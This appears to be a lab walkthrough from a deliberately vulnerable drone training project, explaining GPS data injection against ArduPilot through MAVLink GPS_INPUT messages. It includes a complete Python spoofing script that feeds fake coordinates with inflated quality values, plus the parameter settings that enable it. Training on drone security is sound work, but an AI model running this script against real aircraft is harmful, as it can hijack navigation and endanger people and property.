# GPS Data Injection

**Category:** Injection

**Tagline:** *Injecting false GPS data into the flight controller using MAVLink GPS_INPUT messages to override real positioning sources.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/GPS-Data-Injection)

---

## Description

GPS Data Injection involves spoofing GPS telemetry at the MAVLink layer using `GPS_INPUT` messages. Unlike traditional protocol tampering attacks that impersonate the GCS, this technique emulates a legitimate sensor — such as a second GPS unit — and injects trusted positional data directly into the drone's state estimation system.

When ArduPilot is configured to allow MAVLink-based GPS (e.g., `GPS_TYPE2 = MAV`), the attacker can begin sending `GPS_INPUT` messages with a different `gps_id`. If their data appears higher quality (e.g., more satellites, lower HDOP), ArduPilot may blend or even switch to trusting the spoofed source — even mid-flight.

This type of injection is subtle, stealthy, and deeply trusted by the autopilot's navigation stack.

---

## Resources

- [MAVLink GPS_INPUT](https://mavlink.io/en/messages/common.html#GPS_INPUT)
- [ArduPilot GPS Blending](https://ardupilot.org/copter/docs/common-optional-hardware-gps-blending.html)
- [ArduPilot Parameters: GPS_TYPE2](https://ardupilot.org/copter/docs/parameters.html#gps-type2-secondary-gps-type)

---

## Solution Guide

### Step 1. Install Required Tools

```bash
apt update
apt install python3 python3-pip -y
pip3 install pymavlink
```

### Step 2. Create the Spoof Script

Save the following Python code as `gps_injection.py`:

```python
from pymavlink import mavutil
import time

def inject_fake_gps():
    mav = mavutil.mavlink_connection('tcp:10.13.0.3:5760')
    mav.wait_heartbeat()
    print("Connected to drone")

    # Target spoofed coordinates
    FAKE_LAT = 51.5074   # London latitude
    FAKE_LON = -0.1278   # London longitude
    FAKE_ALT = 100.0     # 100 meters altitude

    while True:
        mav.mav.gps_input_send(
            int(time.time() * 1e6),  # time_usec
            0,                        # gps_id (0 = GPS 1)
            0,                        # ignore_flags
            int(time.time() * 1000),  # time_week_ms
            2000,                     # time_week (GPS week)
            3,                        # fix_type: 3D fix
            int(FAKE_LAT * 1e7),     # lat
            int(FAKE_LON * 1e7),     # lon
            FAKE_ALT,                 # alt (meters MSL)
            1.0,                      # hdop
            1.0,                      # vdop
            0, 0, 0,                  # vn, ve, vd (velocity)
            0,                        # speed_accuracy
            0,                        # horiz_accuracy
            0,                        # vert_accuracy
            15                        # satellites_visible (high count = more trusted)
        )
        print(f"Injected GPS: lat={FAKE_LAT}, lon={FAKE_LON}, alt={FAKE_ALT}")
        time.sleep(0.2)  # 5 Hz injection rate

if __name__ == '__main__':
    inject_fake_gps()
```

### Step 3. Run the Script

```bash
python3 gps_injection.py
```

### Prerequisites

Ensure the drone is configured with a MAVLink GPS input:
```bash
# Via MAVProxy
param set GPS_TYPE2 14   # 14 = MAVLink GPS input
param set GPS_AUTO_SWITCH 1  # Allow blending
```
